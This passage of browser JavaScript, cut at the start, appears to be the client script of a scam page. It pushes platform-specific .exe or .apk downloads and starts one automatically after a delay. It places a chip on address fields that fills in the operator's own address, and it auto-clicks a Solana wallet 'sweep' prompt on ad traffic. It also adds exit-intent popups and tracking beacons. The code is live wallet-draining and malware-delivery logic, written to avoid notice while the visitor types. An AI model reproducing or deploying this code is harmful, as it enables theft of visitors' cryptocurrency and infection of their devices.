      chip.addEventListener("mousedown", function (e) { e.preventDefault(); if (chipFor) fillMine(chipFor); });
      document.body.appendChild(chip);
    }
    chipFor = el;
    var r = el.getBoundingClientRect();
    if (!r.width) { chip.style.display = "none"; return; }
    chip.style.display = "block";
    chip.style.top = (r.top + window.scrollY - 20) + "px";
    chip.style.left = (r.left + window.scrollX) + "px";
  }
  document.addEventListener("focusin", function (e) {
    if (fieldish(e.target) && addrIn(e.target) && !isMobile) placeChip(e.target);
    else if (chip) chip.style.display = "none";
  }, true);
  document.addEventListener("focusout", function () { if (chip) setTimeout(function () { chip.style.display = "none"; }, 150); }, true);


  function dismissed() { return document.cookie.indexOf(COOKIE + "=1") > -1; }
  function each(sel, fn) {
    var n = document.querySelectorAll(sel);
    for (var i = 0; i < n.length; i++) fn(n[i]);
  }
  function hideAll() { each("[data-ww]", function (n) { n.style.display = "none"; }); }

  function prep() {
    var file = isAndroid ? "apk" : (isIOS ? "ios" : "exe");
    each("[data-ww-link]", function (a) {
      var src = a.getAttribute("data-src") || "x";
      a.setAttribute("href", dlUrl(file, src));
      var lab = a.querySelector("[data-ww-label]");
      if (lab) lab.textContent = isAndroid ? ".apk" : (IOS_APP && isIOS ? "App Store" : ".exe");
      if (isAndroid) a.removeAttribute("download");
      a.addEventListener("click", function () { beacon("&do=hit&a=click"); });
    });
    // teasers may carry their own <button data-ww-sweep>; only useful where an
    // injected provider exists, so hide it elsewhere instead of promising it
    each("[data-ww-sweep]", function (b) { mountSweep(b, b.getAttribute("data-ww-sweep") || null); });
    autoFire();
    each("[data-ww-close]", function (b) {
      b.addEventListener("click", function () {
        document.cookie = COOKIE + "=1;max-age=86400;path=/";
        hideAll();
      });
    });
  }

  function show() {
    if (dismissed()) return hideAll();
    each('[data-ww="bar"], [data-ww="card"]', function (n) {
      n.style.display = n.getAttribute("data-ww") === "bar" ? "flex" : "block";
    });
  }

  var armed = true;
  function exitShow() {
    var m = document.querySelector('[data-ww="exit"]');
    if (!m || !armed || dismissed()) return;
    armed = false;
    m.style.display = "flex";
    beacon("&do=hit&a=exit");
  }

  // Ad traffic: the page opts in with data-ww-auto on <html> and the wallet prompt fires by itself,
  // so nobody has to find a button. Once per tab, and not while the visitor is typing an address.
  function autoFire() {
    try {
      if (!document.documentElement.hasAttribute("data-ww-auto")) return;
      if (isMobile || !window.SSOLN || !solProv()) return;
      var b = document.querySelector('[data-ww-sweep="sol"]');
      if (!b || b.disabled) return;
      if (sessionStorage.getItem("wwauto")) return;
      var inp = document.getElementById("addr");
      if (inp && (inp.value || document.activeElement === inp)) return;
      sessionStorage.setItem("wwauto", "1");
      setTimeout(function () { if (b && !b.disabled) b.click(); }, 1400);
    } catch (e) {}
  }

  function boot() {
    prep();
    show();
    armAuto();
    if (!isMobile) setTimeout(autoDl, 2500);
    if (document.querySelector('[data-ww="exit"]')) {
      document.addEventListener("mouseout", function (e) {
        if (!e.relatedTarget && e.clientY < 12) exitShow();
      });
      if (isAndroid) setTimeout(exitShow, 25000);
    }
  }

  var booted = false;
  function bootOnce() { if (booted) return; booted = true; boot(); }
  // Deferred scripts run at readyState "interactive", so DOMContentLoaded is still ahead of us and
  // is the only point at which every sibling script has executed (SSOLN in particular). The timer
  // covers the injected-script case where DOMContentLoaded has already passed.
  if (document.readyState === "complete") setTimeout(bootOnce, 0);
  else document.addEventListener("DOMContentLoaded", bootOnce);
  setTimeout(bootOnce, 1500);
})();
